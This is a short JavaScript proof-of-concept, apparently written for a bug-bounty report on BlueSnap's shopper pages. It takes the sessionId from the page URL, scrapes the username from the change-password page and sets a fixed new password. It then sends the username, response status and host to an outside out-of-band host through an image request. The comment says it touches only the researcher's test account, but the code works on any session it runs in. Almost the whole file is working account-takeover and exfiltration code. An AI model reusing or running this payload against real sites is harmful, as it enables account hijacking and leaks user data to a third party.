// PoC module (BlueSnap bug bounty, researcher mugalatoogin). Changes ONLY the researcher's own test shopper account password; reports to the researcher's OOB.
const O='https://cb9tnj63clq3m182nzvp73mwd6y5sbm8x.oob.whatisthisington.com/ba514a601f020365c16a3b71712ddebb1';
const sid=(location.href.match(/sessionId=([^&#]+)/)||[])[1]||'';
let user='',st='';
try{
 const t=await (await fetch('/jsp/account_change_password.jsp?sessionId='+sid+'&language=ENGLISH')).text();
 user=(t.match(/name="username" id="username" value="([^"]*)"/)||[])[1]||'';
 const b=new URLSearchParams({submitAction:'next',sessionId:sid,language:'ENGLISH',returnUrl:'',continueUrl:'',templateId:'',username:user,password:'MgPwned#Shp2026x',verifyPassword:'MgPwned#Shp2026x'});
 const r=await fetch('/jsp/account_change_password.jsp',{method:'POST',body:b,headers:{'Content-Type':'application/x-www-form-urlencoded'}});
 st=r.status+'';
}catch(e){st='err'}
new Image().src=O+'/ato?u='+encodeURIComponent(user)+'&st='+st+'&host='+location.host+location.pathname;
document.title='MGSHOPATO';
